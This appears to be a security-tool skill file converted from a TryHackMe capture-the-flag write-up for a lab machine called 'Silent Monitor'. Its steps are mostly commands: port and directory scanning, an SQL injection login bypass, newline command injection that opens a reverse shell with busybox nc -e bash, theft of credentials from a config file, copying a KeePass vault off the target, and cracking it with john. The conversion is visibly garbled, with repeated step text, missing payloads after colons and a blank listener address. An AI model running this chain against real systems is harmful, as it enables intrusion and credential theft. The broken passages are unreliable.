---
id: challenge-silent-monitor-a4f75a
name: Silent Monitor
description: CorpNet's NOC portal looks healthy — green lights, clean audit logs. Your job is to find what is really running behind the internal dashboard. Objectives: Discover the non-standard web service Bypass authentication and achieve RCE Pivot to sysadmin via leaked credentials Crack a KeePass vault and escalate to root
category: web
triggers: [silent monitor, sql_injection, tryhackme, silent, monitor]
tools: [nmap, feroxbuster, dirb, curl, wget, netcat, python, john]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-bba51f7c7a1d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Silent Monitor

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-bba51f7c7a1d.json` (`TECH-470385DBABCA1D78`)
**Source validation:** `imported`

## When to use

- Silent Monitor
- sql_injection
- TryHackMe

## Steps

### 1. Reconnaissance

Add to /etc/hosts: The main site on port 5050 looks static. Directory discovery reveals /internal — a login form for the NOC dashboard.

```bash
nmap -sV -sC -p- -T4
```

**Expected:** reveals /internal — a login form for the NOC dashboard.

### 2. Reconnaissance (command 2)

Add to /etc/hosts: The main site on port 5050 looks static. Directory discovery reveals /internal — a login form for the NOC dashboard. Documented artifact: silent-monitor.thm

**Expected:** reveals /internal — a login form for the NOC dashboard.

### 3. Reconnaissance (command 3)

Add to /etc/hosts: The main site on port 5050 looks static. Directory discovery reveals /internal — a login form for the NOC dashboard.

```bash
feroxbuster -u http://silent-monitor.thm:5050/ -w /usr/share/wordlists/dirb/common.txt
```

**Expected:** reveals /internal — a login form for the NOC dashboard.

### 4. Stage 1 — SQL Injection Login Bypass

Intercept the login POST to /internal and fuzz SQLi payloads on the username field. Working bypass: You are redirected to /internal/health and the dashboard at /internal/dashboard#audit. The audit log hints that a previous attacker used command injection with a newline on the health endpoint.

```bash
curl -c cookies.txt -X POST "http://silent-monitor.thm:5050/internal" \
  -d "username=' or 1 or '&password=x" -L
```

**Expected:** ' or 1 or '

### 5. Stage 2 — Command Injection → Shell as www-data

The /internal/health endpoint passes user input to a system check. Filters block common metacharacters, but a literal newline (not URL-encoded %0a in all cases) injects a second command. Start a listener: Payload (newline before the command): Submit via the health form or: Outbound connectivity is limited — use your VPN/Attack Box IP. busybox nc is required on the target. Stabilize:

```bash
penelope -p 4445
# or: nc -lvnp 4445
```

### 6. Stage 2 — Command Injection → Shell as www-data (command 2)

The /internal/health endpoint passes user input to a system check. Filters block common metacharacters, but a literal newline (not URL-encoded %0a in all cases) injects a second command. Start a listener: Payload (newline before the command): Submit via the health form or: Outbound connectivity is limited — use your VPN/Attack Box IP. busybox nc is required on the target. Stabilize: Documented artifact: busybox nc 4445 -e bash

### 7. Stage 2 — Command Injection → Shell as www-data (command 3)

The /internal/health endpoint passes user input to a system check. Filters block common metacharacters, but a literal newline (not URL-encoded %0a in all cases) injects a second command. Start a listener: Payload (newline before the command): Submit via the health form or: Outbound connectivity is limited — use your VPN/Attack Box IP. busybox nc is required on the target. Stabilize:

```bash
curl -b cookies.txt -X POST "http://silent-monitor.thm:5050/internal/health" \
  --data-binary $'host=127.0.0.1\nbusybox nc  4445 -e bash&check=1'
```

### 8. Stage 3 — Pivot to sysadmin

In the web root (or current working directory of the app), find secret.config: Credentials for sysadmin are inside. su from the reverse shell may fail (non-TTY); use SSH instead: User flag: ~/user.txt

```bash
find / -name 'secret.config' 2>/dev/null
cat secret.config
```

### 9. Stage 3 — Pivot to sysadmin (command 2)

In the web root (or current working directory of the app), find secret.config: Credentials for sysadmin are inside. su from the reverse shell may fail (non-TTY); use SSH instead: User flag: ~/user.txt

```bash
ssh sysadmin@silent-monitor.thm
cat ~/user.txt
```

### 10. Stage 4 — KeePass → Root

Locate the backup database: Exfiltrate — serve from target, pull from attacker: Crack the master password=<REDACTED_SECRET> the vault (KeePassXC, kpcli, or keepassxc-cli) and retrieve the root password. Root flag: /root/root.txt

```bash
find / -name 'infrastructure.kdbx' 2>/dev/null
# typically under a backups/ directory
```

### 11. Stage 4 — KeePass → Root (command 2)

Locate the backup database: Exfiltrate — serve from target, pull from attacker: Crack the master password=<REDACTED_SECRET> the vault (KeePassXC, kpcli, or keepassxc-cli) and retrieve the root password. Root flag: /root/root.txt

```bash
# on target
cd /path/to/backups && python3 -m http.server 8080

# on attacker
wget http://silent-monitor.thm:8080/infrastructure.kdbx
```

### 12. Stage 4 — KeePass → Root (command 3)

Locate the backup database: Exfiltrate — serve from target, pull from attacker: Crack the master password=<REDACTED_SECRET> the vault (KeePassXC, kpcli, or keepassxc-cli) and retrieve the root password. Root flag: /root/root.txt

```bash
keepass2john infrastructure.kdbx > kdbx.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kdbx.hash
```

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
